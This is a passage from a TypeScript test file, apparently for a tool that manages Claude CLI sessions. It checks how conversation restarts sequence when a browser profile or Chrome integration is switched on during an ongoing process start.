    const conv = await H.sm.create(H.project.id, { accountId: H.personal.id });
    await H.sendAndWait(conv.id, 'Hello');
    H.extraEnv.FAKE_CLAUDE_INIT_DELAY_MS = '800';
    const switched = H.sm.continueOn(conv.id, H.work.id, { mode: 'clean', acknowledgeCrossOrg: true, message: 'Carry on' });
    await H.waitFor(() => (H.log().length >= 2 ? true : undefined), 'the target starting');
    await H.sm.setBrowserProfile(conv.id, HARBOR_PROFILE);
    expect(H.state(conv.id)!.browser).toEqual({ profileId: HARBOR_PROFILE, connected: false, sites: [] });
    await switched;
    delete H.extraEnv.FAKE_CLAUDE_INIT_DELAY_MS;
    expect(H.log()).toHaveLength(2);
    await H.waitFor(() => (H.log().length >= 3 && H.state(conv.id)?.browser?.connected && H.state(conv.id)?.phase === 'idle' ? true : undefined), 'the restart with the browser');
    expect(notes(conv.id)).toContain(BROWSER_ON_NOTE);
    expect(H.log()[2]!.CLAUDE_CONFIG_DIR).toBe(H.work.configDir);
  });

  it('a profile picked while another restart starts the process restarts it once more when that restart is done', async () => {
    const browser = scriptedBrowser();
    H.browser = browser.host;
    const conv = await H.sm.create(H.project.id, { accountId: H.personal.id });
    await H.sendAndWait(conv.id, 'Hello');
    H.extraEnv.FAKE_CLAUDE_INIT_DELAY_MS = '800';
    const chrome = H.sm.setChrome(conv.id, true);                      // restarts the idle process at once
    await H.waitFor(() => (H.log().length >= 2 ? true : undefined), 'the restart starting');
    delete H.extraEnv.FAKE_CLAUDE_INIT_DELAY_MS;
    await H.sm.setBrowserProfile(conv.id, HARBOR_PROFILE);           // waits for that start, which declared no browser
    await chrome;
    await H.waitFor(() => (H.log().length >= 3 && H.state(conv.id)?.browser?.connected && H.state(conv.id)?.phase === 'idle' ? true : undefined), 'the restart with the browser');
    // The Chrome restart launched with Claude in Chrome; the one after it, with the agent profile, does not — the profile supersedes it,
    // because Claude in Chrome drives the owner's own Chrome, which comes to the front (§5.19).
    expect(H.log()[1]!.argv).toContain('--chrome');
    expect(H.log()[2]!.argv).not.toContain('--chrome');
    expect(H.store.getConversation(conv.id)!.chrome).toBe(true);   // the choice is kept, for when the profile is cleared
    expect(notes(conv.id)).toEqual(expect.arrayContaining([CHROME_ON_NOTE, BROWSER_ON_NOTE]));
    expect(H.state(conv.id)!.phase).toBe('idle');
  });
});
